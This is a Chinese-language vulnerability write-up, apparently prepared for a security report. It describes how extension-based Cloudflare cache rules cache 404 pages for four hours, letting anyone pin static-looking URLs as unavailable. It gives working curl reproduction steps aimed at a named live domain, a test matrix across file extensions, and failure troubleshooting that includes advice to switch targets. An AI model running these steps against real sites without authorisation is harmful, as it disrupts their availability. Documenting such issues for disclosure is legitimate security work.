# Cloudflare 按扩展名 Cache Rule 把 404 错误页一起缓存 4 小时

## 一、原理

Cloudflare Cache Rules 常见写法：「URL 以静态扩展名结尾 → Cache Everything / Edge TTL 14400」。该规则匹配的是 **URL 后缀**，不区分源站回 200 还是 404。于是：

- 任意**不存在**的路径，只要以 `.css/.js/.png/.svg/.woff2/.ico/.jpg/.gif/.pdf` 结尾，源站返回的 404 会被边缘缓存，TTL 继承规则 = 14400 秒（4 小时）。
- 首包 `cf-cache-status: MISS`（回源），之后同 URL 在边缘 `HIT` + `Age` 递增。
- 命中后即使源站随后上线了该资源，缓存未过期/未 purge 前边缘继续吐 404。

这就是 **URL 钉死（cache pinning）** 原语：把任意「静态外观」URL 在 4 小时内锁死为 404，属缓存投毒型 DoS。

限制（必须写进报告口径）：
- **不能改写已存在资源的 200 响应**——只有源站本来 404 的路径才被缓存。
- **动态业务响应不入缓存**（`/shop/*`、`/dealer` 均 `DYNAMIC`），不能借它缓存他人 PII。
- 影响面 = 静态外观 URL 的可用性，严重度 low，但会跨边缘节点扩散。

## 二、前置条件

- 目标在 Cloudflare 后面（响应带 `cf-ray` / `cf-cache-status` / `server: cloudflare`）。
- Cloudflare 配了按扩展名的 Cache Everything 规则，Edge TTL / Browser TTL > 0（本例 14400s）。
- 无需任何凭据、Cookie、body。

## 三、复现步骤（实测命令）

### 1) 选高熵、绝对不存在的静态后缀路径，避免撞真实资源

```bash
T=https://gptteam.top
U="/cacheproof$(date +%s%N | cut -c1-12).css"     # 例 /cacheproof1794685977.css
UA="${ARTEX_UA:-Mozilla/5.0}"
```

### 2) 首包：期望回源 MISS + 4h 缓存指令

```bash
curl -sk --http2 --noproxy '*' -A "$UA" -D - -o /tmp/cf1.body "$T$U"
```

判据（缺一不算成立）：

```
HTTP/2 404
cache-control: max-age=14400
cf-cache-status: MISS
cf-ray: <随机>-<COLO>
content-type: application/json
content-length: 22
```
body：`{"detail":"Not Found"}`（不同框架体长不同，关键看 404 + cache-control + MISS）。

### 3) 1–5 秒后同 URL 再取：期望边缘 HIT + Age

```bash
sleep 2
curl -sk --http2 --noproxy '*' -A "$UA" -D - -o /tmp/cf2.body "$T$U"
```

判据：

```
HTTP/2 404
age: 1..5
cache-control: max-age=14400
cf-cache-status: HIT
cf-ray: <随机>-<COLO>      # 可与首包不同节点
```

`MISS→HIT`、`Age` 从 0 起算、`cache-control` 保留 14400 = 错误页被缓存 4 小时，成立。

### 4) 扩展名对照矩阵（证明是「按扩展名规则」而非「全局缓存」）

```bash
R=$(date +%s)
for e in css js png svg woff2 ico jpg gif pdf html json map txt xml; do
  u="$T/zzz$R.$e"
  a=$(curl -sk --http2 --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}|%{size_download}' "$u")
  h=$(curl -sk --http2 --noproxy '*' -A "$UA" -D - -o /dev/null "$u" \
      | tr -d '\r' | grep -iE '^(cf-cache-status|cache-control|age):' | paste -sd' ')
  echo "$e -> $a | $h"
done
# 无扩展名对照
curl -sk --http2 --noproxy '*' -A "$UA" -D - -o /dev/null "$T/zzz$R" | tr -d '\r' | grep -iE 'cf-cache-status|cache-control'
```

实测形态：

| 后缀 | 首包 | 次包 | Cache-Control |
|---|---|---|---|
| .css .js .png .svg .woff2 .ico .jpg .gif .pdf | 404 MISS | 404 HIT | max-age=14400 |
| .html .json .map .txt .xml / 无扩展名 | 404 DYNAMIC | 404 DYNAMIC | 无 |

### 5) 动态业务响应阴性对照（界定利用边界）

```bash
curl -sk --http2 --noproxy '*' -A "$UA" -D - -o /dev/null \
  "$T/shop/orders/<order_token>/status" | tr -d '\r' | grep -iE 'HTTP/|cf-cache-status|cache-control|age'
# 期望：200 + cf-cache-status: DYNAMIC + 无 cache-control + 无 age
```

## 四、判定与利用

成立三连：
1. 静态后缀的不存在路径返回 404；
2. 该 404 带正数 `cache-control: max-age`（本例 14400）；
3. 第二次请求 `cf-cache-status: HIT` 且出现 `Age`。

可用性：
- 把静态资源 / 未来上传物 / 发票 PDF 等静态外观 URL 钉死 404，持续 4 小时并随边缘节点扩散；
- 对已存在 200 资源无效；配合发布时序（先缓存 404，再让源站上线资源）可造成上线后短时不可用；
- 不能缓存动态页面或 PII。

## 五、失败时的常见原因

- **全 DYNAMIC 且无 Cache-Control**：没有按扩展名的 Cache Everything 规则，或规则只匹配已存在资源——换目标。
- **首包 HIT 但无 Age**：命中别的预置缓存，换更高熵路径重试。
- **首包 200/301**：路径撞真实资源/目录重定向，换随机串。
- **响应带 `set-cookie`**：Cloudflare 默认不缓存带 Set-Cookie 的响应，404 不会 HIT。
- **`cache-control: no-store/private`**：源站头压过规则，规则未生效。
- **本机代理干扰**：一律 `--noproxy '*'`，否则可能读到代理自己的错误页。
- **同 URL 第二次仍 MISS**：随机量放在 query 且 query 进缓存键，改放到 path。